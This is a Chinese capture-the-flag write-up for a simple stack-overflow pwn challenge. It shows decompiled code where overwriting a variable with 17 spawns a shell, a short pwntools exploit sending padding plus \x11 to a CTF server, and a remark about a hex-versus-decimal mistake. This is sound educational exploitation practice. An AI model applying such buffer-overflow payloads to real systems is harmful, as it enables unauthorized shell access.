

# 这道题其实不难，但是在思考的时候居然犯了一个很低级的错误


保护全开，这是IDA：

```c
int v5; // [esp-10h] [ebp-1Ch]

  var[13] = 0;
  var[14] = 0;
  init();
  puts("What's your name?");
  __isoc99_scanf("%s", var, v4, v5);
  if ( *(_QWORD *)&var[13] )
  {
    if ( *(_QWORD *)&var[13] == 17LL )
      system("/bin/sh");
    else
      printf(
        "something wrong! val is %d",
        var[0],
        var[1],
        var[2],
        var[3],
        var[4],
        var[5],
        var[6],
        var[7],
        var[8],
        var[9],
        var[10],
        var[11],
        var[12],
        var[13],
        var[14]);
  }
  else
  {
    printf("%s, Welcome!\n", var);
    puts("Try do something~");
  }
  return 0;
}
```

只需要把var\[13]改为17就可以了，对应的ASCII字符是 \x11，然后经过调试发现存储是按四个字节进行存储的


# exp

```python
from pwn import *

context.log_level='debug'
p = process('./d')
p=remote("1032caebe06f8fc247376d8b.tcp-ctf2.dasctf.com", 9999, ssl=True)
# gdb.attach(p)

p.recvuntil(b"What's your name?")

payload=b'aaaa'*13+b'\x11'
p.sendline(payload)

p.interactive()

```


# 这里犯了个低级错误

在打payload的时候乘以的是0x13，完全没注意到16进制和10进制在进10的时候是有区别的